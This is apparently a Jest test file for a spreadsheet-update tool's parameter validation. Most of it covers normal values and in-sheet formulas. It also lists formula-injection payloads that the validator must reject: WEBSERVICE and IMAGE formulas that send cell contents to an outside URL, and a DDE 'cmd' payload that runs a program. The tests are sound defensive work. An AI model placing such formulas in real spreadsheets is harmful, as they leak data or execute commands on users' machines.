import { UpdateSpreadsheetTool } from './update-spreadsheet-tool.entity';

describe('UpdateSpreadsheetTool', () => {
  it('accepts string, number, Boolean, and null spreadsheet cells', () => {
    const tool = new UpdateSpreadsheetTool();

    expect(
      tool.validateParams({
        artifact_id: '323e4567-e89b-12d3-a456-426614174000',
        columns: ['Category', 'Amount'],
        rows: [
          ['Rent', 1200],
          ['Notes', null],
          [true, false],
        ],
        expected_version: 2,
      }),
    ).toEqual({
      artifact_id: '323e4567-e89b-12d3-a456-426614174000',
      columns: ['Category', 'Amount'],
      rows: [
        ['Rent', 1200],
        ['Notes', null],
        [true, false],
      ],
      expected_version: 2,
    });
  });

  it.each([
    '=WEBSERVICE("https://example.com/?d="&A2)',
    '=IMAGE("https://example.com/"&A2)',
    "=cmd|'/c calc'!A0",
    '=INDIRECT("A"&ROW())',
  ])(
    'rejects a formula that can send data outside the worksheet: %s',
    (formula) => {
      const tool = new UpdateSpreadsheetTool();

      expect(() =>
        tool.validateParams({
          artifact_id: '323e4567-e89b-12d3-a456-426614174000',
          expected_version: 2,
          columns: ['Value', 'Total'],
          rows: [[1, formula]],
        }),
      ).toThrow(/only cells of this worksheet/);
    },
  );

  it('keeps accepting worksheet formulas', () => {
    const tool = new UpdateSpreadsheetTool();
    const rows = [[1, '=SUM($A$2:A2)*2']];

    expect(
      tool.validateParams({
        artifact_id: '323e4567-e89b-12d3-a456-426614174000',
        expected_version: 2,
        columns: ['Value', 'Total'],
        rows,
      }),
    ).toMatchObject({ rows });
  });
});
